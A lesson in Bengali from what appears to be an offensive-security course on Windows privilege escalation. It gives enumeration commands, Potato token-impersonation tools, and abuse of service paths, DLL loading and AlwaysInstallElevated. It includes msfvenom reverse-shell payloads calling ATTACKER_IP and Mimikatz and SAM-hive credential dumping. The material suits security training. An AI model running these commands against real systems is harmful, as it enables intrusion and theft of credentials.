# ক্লাস ২৬: Windows Privilege Escalation 🪟⬆️

## 📌 এই ক্লাসে যা শিখবেন

- Windows PrivEsc মেথডলজি
- Token Impersonation
- Unquoted Service Paths
- DLL Hijacking
- AlwaysInstallElevated
- WinPEAS ও PowerUp

---

## ১. প্রাথমিক Enumeration

```cmd
:: সিস্টেম ইনফো
systeminfo
hostname
whoami /all
whoami /priv

:: ইউজার ও গ্রুপ
net user
net localgroup Administrators
net user <username>

:: নেটওয়ার্ক
ipconfig /all
netstat -an
route print

:: সার্ভিস
wmic service list brief
sc query state= all

:: ইনস্টলড সফটওয়্যার
wmic product get name,version,vendor

:: Scheduled Tasks
schtasks /query /fo TABLE /v

:: Patch Level
wmic qfe list brief
```

---

## ২. Token Impersonation (Potato Attacks)

```
SeImpersonatePrivilege বা SeAssignPrimaryTokenPrivilege থাকলে:

টুলস:
├── JuicyPotato → Windows 7/Server 2008
├── PrintSpoofer → Windows 10/Server 2016+
├── RoguePotato → উন্নত JuicyPotato
├── GodPotato → সর্বাধুনিক
└── SweetPotato → একাধিক technique

# PrintSpoofer
PrintSpoofer.exe -c "c:\windows\system32\cmd.exe" -i

# GodPotato
GodPotato.exe -cmd "cmd /c whoami"
```

---

## ৩. Unquoted Service Paths

```cmd
:: Unquoted paths খুঁজুন
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows"

:: উদাহরণ:
:: Service Path: C:\Program Files\My App\My Service\service.exe
:: Windows চেষ্টা করবে:
:: C:\Program.exe
:: C:\Program Files\My.exe
:: C:\Program Files\My App\My.exe
:: C:\Program Files\My App\My Service\service.exe

:: exploitation:
:: C:\Program Files\My App\ ফোল্ডারে writable হলে:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f exe -o "My.exe"
:: সার্ভিস রিস্টার্ট হলে reverse shell পাবেন!
```

---

## ৪. DLL Hijacking

```
যখন কোনো প্রোগ্রাম DLL লোড করে, Windows নির্দিষ্ট ক্রমে খোঁজে:
১. অ্যাপ্লিকেশন ডিরেক্টরি
২. System directory (C:\Windows\System32)
৩. Windows directory
৪. Current directory
৫. PATH directories

যদি অ্যাপ ডিরেক্টরিতে writable হয়:
→ ম্যালিশাস DLL সেখানে রাখুন
→ প্রোগ্রাম চালু হলে আপনার DLL লোড হবে
```

---

## ৫. AlwaysInstallElevated

```cmd
:: চেক করুন
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

:: যদি দুটোই 0x1 হয়:
:: MSI package তৈরি করুন
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f msi -o shell.msi

:: ইনস্টল করুন (SYSTEM হিসেবে চলবে!)
msiexec /quiet /qn /i shell.msi
```

---

## ৬. Credentials সংগ্রহ

```cmd
:: SAM/SYSTEM backup
reg save HKLM\SAM sam
reg save HKLM\SYSTEM system

:: Saved credentials
cmdkey /list
:: যদি credentials থাকে:
runas /savecred /user:admin "cmd.exe /c whoami > C:\temp\output.txt"

:: WiFi passwords
netsh wlan show profiles
netsh wlan show profile name="WiFiName" key=clear

:: Mimikatz (⭐)
mimikatz.exe
privilege::debug
sekurlsa::logonpasswords    # Memory থেকে credentials
lsadump::sam                # SAM database
```

---

## ৭. অটোমেটেড টুলস

```powershell
# WinPEAS
.\winPEASx64.exe

# PowerUp (PowerShell)
Import-Module .\PowerUp.ps1
Invoke-AllChecks

# Seatbelt
.\Seatbelt.exe -group=all

# SharpUp
.\SharpUp.exe
```

---

## ✅ চেকলিস্ট

- [ ] Windows PrivEsc enumeration করতে পারি
- [ ] Token Impersonation (Potato) বুঝি
- [ ] Unquoted Service Paths exploit করতে পারি
- [ ] Credentials সংগ্রহ (Mimikatz) পারি
- [ ] WinPEAS/PowerUp চালাতে পারি

---

[⬅️ আগের ক্লাস](class-25.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ২৭ — ম্যালওয়্যার অ্যানালাইসিস](class-27.md)
